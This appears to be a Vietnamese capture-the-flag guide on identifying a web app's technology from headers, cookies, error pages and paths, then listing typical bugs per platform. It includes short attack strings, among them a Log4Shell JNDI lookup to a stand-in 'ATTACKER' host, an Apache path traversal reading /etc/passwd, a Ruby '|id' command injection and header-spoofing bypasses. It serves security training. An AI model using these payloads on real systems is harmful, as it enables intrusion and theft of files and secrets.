# Nhận diện công nghệ

Biết bài viết bằng ngôn ngữ gì, framework gì là bạn đã loại được một nửa số payload không cần thử. Payload Jinja2 gửi vào một ứng dụng PHP thì mãi mãi không chạy. Ngược lại, mỗi nền tảng lại có vài lỗi "đặc sản" mà người ra đề rất thích dùng.

## Mục lục

- [Nhìn header phản hồi](#nhìn-header-phản-hồi)
- [Nhìn tên cookie](#nhìn-tên-cookie)
- [Nhìn trang lỗi](#nhìn-trang-lỗi)
- [Nhìn đường dẫn và tệp tĩnh](#nhìn-đường-dẫn-và-tệp-tĩnh)
- [Tìm phiên bản](#tìm-phiên-bản)
- [Đặc sản lỗi theo nền tảng](#đặc-sản-lỗi-theo-nền-tảng)

## Nhìn header phản hồi

| Header | Ví dụ giá trị | Cho biết |
|---|---|---|
| `Server` | `nginx/1.25.3`, `Apache/2.4.58 (Debian)`, `Microsoft-IIS/10.0` | Máy chủ web hoặc proxy đứng trước |
| `Server` | `Werkzeug/3.0.1 Python/3.12.1`, `gunicorn`, `uvicorn` | Ứng dụng Python (Flask, FastAPI...) |
| `Server` | `Kestrel` | ASP.NET Core |
| `X-Powered-By` | `Express`, `PHP/8.2.12`, `ASP.NET`, `Next.js` | Framework hoặc ngôn ngữ |
| `X-AspNet-Version`, `X-AspNetMvc-Version` | `4.0.30319` | ASP.NET kiểu cũ |
| `X-Cache`, `Age`, `Via`, `X-Varnish`, `CF-Cache-Status` | `HIT`, `MISS` | Có bộ nhớ đệm hoặc CDN phía trước |

## Nhìn tên cookie

| Tên cookie | Công nghệ |
|---|---|
| `PHPSESSID` | PHP |
| `laravel_session`, `XSRF-TOKEN` | Laravel (PHP) |
| `ci_session` | CodeIgniter (PHP) |
| `session` với giá trị có 2 dấu chấm, bắt đầu bằng `eyJ` hoặc `.eJ` | Flask (Python) |
| `sessionid`, `csrftoken` | Django (Python) |
| `connect.sid` với giá trị bắt đầu bằng `s%3A` | Express với express-session (Node.js) |
| `JSESSIONID` | Java (Tomcat, Spring, Jetty...) |
| `ASP.NET_SessionId`, `.AspNetCore.Session`, `.AspNetCore.Antiforgery.*` | ASP.NET |
| `_tenapp_session` với giá trị có `--` | Ruby on Rails |
| `rack.session` | Ruby (Sinatra, Rack) |
| `wordpress_logged_in_*` | WordPress |
| `token`, `jwt`, `access_token` với giá trị `eyJ...` | JWT, xem [JWT](../JWT/README.md) |

## Nhìn trang lỗi

Truy cập một đường dẫn không tồn tại, hoặc gửi dữ liệu sai kiểu, rồi so với bảng sau:

| Trang lỗi trông như | Công nghệ |
|---|---|
| `Cannot GET /duong-dan` | Express (Node.js) |
| `Whitelabel Error Page` | Spring Boot (Java) |
| `The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.` | Flask, Werkzeug (Python) |
| Trang vàng có dòng `Using the URLconf defined in ...` | Django đang bật `DEBUG` |
| Trang traceback có nút mở console | Werkzeug debugger: có thể chạy Python nếu có mã PIN (xem [Path Traversal và LFI](../Path-Traversal-LFI/README.md)) |
| `{"detail":"Not Found"}` | FastAPI (Python) |
| `404 page not found` dạng chữ trơn | Go `net/http` |
| `Fatal error: Uncaught ...`, `Warning: include(...)` | PHP |
| Trang lỗi đẹp của Ignition hoặc Whoops | Laravel đang bật debug |
| `Apache Tomcat/9.0.x - Error report` | Tomcat (Java) |
| `Server Error in '/' Application.` | ASP.NET |
| `Routing Error`, `We're sorry, but something went wrong.` | Ruby on Rails |

## Nhìn đường dẫn và tệp tĩnh

| Dấu hiệu | Công nghệ |
|---|---|
| `.php`, `index.php?page=` | PHP |
| `.jsp`, `.do`, `.action` | Java |
| `.aspx`, `.ashx`, trường ẩn `__VIEWSTATE` | ASP.NET Web Forms |
| `/_next/static/`, thẻ script `__NEXT_DATA__` | Next.js |
| `/wp-content/`, `/wp-admin/` | WordPress |
| `/actuator/health` | Spring Boot |
| `/docs`, `/redoc`, `/openapi.json` | FastAPI |
| `/swagger-ui.html`, `/v3/api-docs` | Spring với springdoc |
| `/graphql`, `/graphiql` | GraphQL |
| `/socket.io/` | Socket.IO (Node.js) |

## Tìm phiên bản

Phiên bản cụ thể là chìa khoá để tra lỗi đã công bố (CVE):

- Header `Server`, `X-Powered-By` hay ghi kèm phiên bản.
- Trang lỗi, trang debug thường in phiên bản framework.
- Thư viện JavaScript hay ghi phiên bản trong comment đầu tệp hoặc trong tên tệp (`jquery-1.8.3.min.js`, `angular.js?v=1.4.7`).
- Đề bài có `Dockerfile`, `package.json`, `requirements.txt`, `composer.json` thì đọc phiên bản từ đó.

Có phiên bản rồi, tìm với từ khoá kiểu `tên_thư_viện phiên_bản CVE` hoặc `tên_thư_viện phiên_bản exploit`.

## Đặc sản lỗi theo nền tảng

### PHP

- **So sánh lỏng `==`**: `"0e123" == "0e456"` là đúng vì cả hai được hiểu là số 0 (gọi là "magic hash"), kể cả trên PHP 8. Trước PHP 8 còn nhiều trò hơn: `0 == "abc"` là đúng, `strcmp([], "abc")` trả về `NULL` nên `!strcmp(...)` thành đúng (PHP 8 báo lỗi `TypeError` thay vì trả về `NULL`).
- **Include tệp theo tham số**: LFI, các wrapper `php://filter`, `data://`, `phar://`. Xem [Path Traversal và LFI](../Path-Traversal-LFI/README.md).
- **`unserialize()` dữ liệu người dùng**: PHP object injection. Xem [Insecure Deserialization](../Insecure-Deserialization/README.md).
- **`extract($_GET)`, `parse_str($chuoi)`**: ghi đè biến bất kỳ trong mã.
- **Hàm chạy chuỗi như mã**: `eval`, `assert` với chuỗi (trước PHP 8), `preg_replace` với cờ `/e` (trước PHP 7).
- **Khoá hàm bằng `disable_functions`**: xem [Sau khi có RCE](06-Sau-Khi-Co-RCE.md#php-bị-khoá-hàm-chạy-lệnh).

### Python: Flask, Django, FastAPI

- **`render_template_string` với dữ liệu người dùng**: SSTI Jinja2, xem [Server-Side Template Injection](../Server-Side-Template-Injection/README.md).
- **Flask `SECRET_KEY` yếu**: giải mã cookie `session`, bẻ khoá offline rồi tự ký cookie của admin.
- **Werkzeug debugger bật**: có console chạy Python, mã PIN tính được nếu đọc được vài tệp hệ thống.
- **`pickle.loads`, `yaml.load` với dữ liệu người dùng**: RCE, xem [Insecure Deserialization](../Insecure-Deserialization/README.md).
- **`os.path.join(thu_muc, ten)`**: nếu `ten` là đường dẫn tuyệt đối (`/etc/passwd`), phần `thu_muc` bị bỏ qua hoàn toàn.
- **`chuoi.format(**du_lieu)` với chuỗi định dạng do người dùng kiểm soát**: đọc được thuộc tính của object, ví dụ `{user.__init__.__globals__}`.
- **Django**: `DEBUG=True` lộ cấu hình, lọc ORM theo trường do người dùng chọn có thể rò rỉ mật khẩu (`password__startswith=`).

### Node.js: Express

- **Prototype pollution**: hàm merge hay gán đệ quy cho phép ghi `__proto__`, có thể dẫn tới RCE qua template engine.
- **NoSQL injection**: Express tự chuyển `a[$ne]=1` thành object `{a: {$ne: "1"}}`. Xem [NoSQL Injection](../NoSQL-Injection/README.md).
- **Nhầm kiểu dữ liệu**: `req.query.x` có thể là mảng hay object chứ không chỉ chuỗi. Các kiểm tra kiểu `x.length < 10`, `x.includes('..')` bị vượt dễ dàng khi `x` là mảng.
- **Template engine**: EJS, Pug, Handlebars, Nunjucks đều có payload RCE.
- **Module `vm` không phải sandbox**: `this.constructor.constructor('return process')()` lấy được `process`.
- **`child_process.exec` ghép chuỗi**: command injection.

### Java: Spring và các framework khác

- **Biểu thức SpEL, OGNL, EL**: template injection và expression injection, xem [Server-Side Template Injection](../Server-Side-Template-Injection/README.md).
- **Deserialization**: dữ liệu bắt đầu bằng `rO0AB`, thư viện JSON cho phép chỉ định lớp (`@type`).
- **Log4Shell**: chuỗi `${jndi:ldap://ATTACKER/a}` ở bất kỳ chỗ nào bị ghi log, với Log4j 2 bản cũ.
- **Spring Boot Actuator lộ ra ngoài**: `/actuator/env`, `/actuator/heapdump` chứa khoá bí mật và mật khẩu.
- **Đường dẫn**: Tomcat hiểu `..;/` khác với proxy phía trước, đọc được `/WEB-INF/web.xml`.
- **XXE**: bộ phân tích XML của Java bản cũ mặc định cho phép thực thể ngoài.

### Ruby: Rails, Sinatra

- **ERB template injection**: `<%= 7*7 %>`.
- **`^` và `$` trong regex của Ruby khớp theo từng dòng**: kiểm tra `/^[a-z]+$/` chấp nhận `abc%0a<payload>`.
- **`open(du_lieu_nguoi_dung)`** (Kernel#open): chuỗi bắt đầu bằng `|` sẽ được chạy như lệnh: `|id`. Ruby 3.3 đánh dấu tính năng này là lỗi thời, và kiểm thử trên Ruby 4.0 cho thấy nó đã bị bỏ hẳn (chỉ còn báo lỗi không tìm thấy tệp). Bài CTF chạy Ruby 3.x trở về trước thì vẫn dính.
- **Deserialization**: Marshal, YAML. Lộ `secret_key_base` thì giả mạo được cookie.
- **Mass assignment** khi quên giới hạn tham số được phép.

### ASP.NET

- **ViewState**: đọc được `web.config` (qua path traversal) là có `machineKey`, từ đó tạo ViewState độc hại để chạy lệnh.
- **Razor template injection**: `@(7*7)`.
- **Path traversal với `..\`** trên Windows.

### Go

- **`encoding/json` so khớp tên trường không phân biệt hoa thường**: `{"isadmin":true}` vẫn gán được vào trường `IsAdmin`. Khi có nhiều khoá trùng tên, giá trị sau cùng thắng. Đây là nguồn của nhiều lỗi "hai bộ phân tích hiểu khác nhau" giữa Go và dịch vụ viết bằng ngôn ngữ khác.
- **Template**: `text/template` và `html/template` không chạy được lệnh tuỳ ý, nhưng gọi được phương thức của object được truyền vào: `{{.}}` in toàn bộ dữ liệu.

### Proxy phía trước: Nginx, Apache

- **Nginx `alias` thiếu dấu `/`** (`location /static { alias /app/static/; }`): `/static../` đi ra thư mục cha.
- **Proxy và ứng dụng chuẩn hoá đường dẫn khác nhau**: proxy chặn `/admin` nhưng ứng dụng vẫn hiểu `/admin/`, `//admin`, `/ADMIN`, `/admin;`, `/%61dmin`.
- **Header được tin tưởng mù quáng**: `X-Forwarded-For: 127.0.0.1`, `X-Real-IP`, `X-Original-URL`, `X-Rewrite-URL`.
- **Apache 2.4.49 và 2.4.50**: path traversal `/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd` (CVE-2021-41773, CVE-2021-42013).
- **Tải lên được `.htaccess`**: biến một đuôi tệp bất kỳ thành tệp PHP chạy được, xem [File Upload](../File-Upload/README.md).
